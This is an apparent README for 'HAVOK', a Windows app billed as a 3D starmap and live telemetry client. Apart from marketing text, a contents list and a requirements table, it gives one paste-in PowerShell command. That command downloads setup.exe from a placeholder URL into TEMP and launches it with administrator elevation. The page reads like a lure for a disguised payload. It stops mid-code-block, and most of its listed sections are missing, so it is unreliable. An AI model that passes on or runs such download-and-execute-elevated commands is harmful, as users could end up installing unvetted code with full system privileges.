# HAVOK — End-User Guide & GUI Reference

> **Native 64-bit Windows 3D Starmap & Live Telemetry Client**  
> Pure C & Win32 APIs • Zero External Runtime Bloat • Real-Time HTTP/JSON Node Exploration

**HAVOK** is a native 64-bit Windows desktop client built for real-time 3D starmap visualization, spatial node exploration, and live HTTP/JSON data telemetry. Engineered in pure C and Win32 APIs for maximum speed and minimal resource overhead, HAVOK delivers an immediate, responsive interface with zero external runtime bloat.

---

## Table of Contents

1. [System Requirements](#system-requirements)
2. [Download & Install (`setup.exe`)](#download--install-setupexe)
3. [First Launch & Installer Setup](#first-launch--installer-setup)
4. [GUI Reference](#gui-reference)
   - [1. Main Application Window](#1-main-application-window)
   - [2. 3D Starmap Viewport](#2-3d-starmap-viewport)
   - [3. Control Toolbar & Action Bar](#3-control-toolbar--action-bar)
   - [4. Node Inspector & Telemetry Panel](#4-node-inspector--telemetry-panel)
   - [5. Status Bar & Diagnostics](#5-status-bar--diagnostics)
5. [Mouse & Keyboard Controls](#mouse--keyboard-controls)
6. [Telemetry JSON Structure & Integration](#telemetry-json-structure--integration)
7. [Installed Files & Architecture](#installed-files--architecture)
8. [Uninstallation & Cleanup](#uninstallation--cleanup)
9. [Troubleshooting & FAQ](#troubleshooting--faq)

---

## System Requirements

| Requirement | Specification |
| :--- | :--- |
| **Operating System** | Windows 10 or Windows 11 (64-bit / x64) |
| **Architecture** | `x86_64` (64-bit) |
| **Privileges** | Administrator elevation required during `setup.exe` installation |
| **Network** | Active internet connection for live HTTPS/JSON endpoint queries |
| **Bundled Runtime DLLs** | Packaged inside `setup.exe` (`libcurl-x64.dll`, `dc2cjson.dll`) |

---

## Download & Install (`setup.exe`)

> **Before running CLI commands:** Replace `"https://github.com"` with the direct release URL to `setup.exe`.

Choose any of the methods below to download and launch **`setup.exe`** on Windows.

### Option 1: PowerShell (`irm` — Invoke-RestMethod)
```powershell
irm "[https://github.com](https://github.com)" -OutFile "$env:TEMP\setup.exe"; Start-Process "$env:TEMP\setup.exe" -Verb RunAs
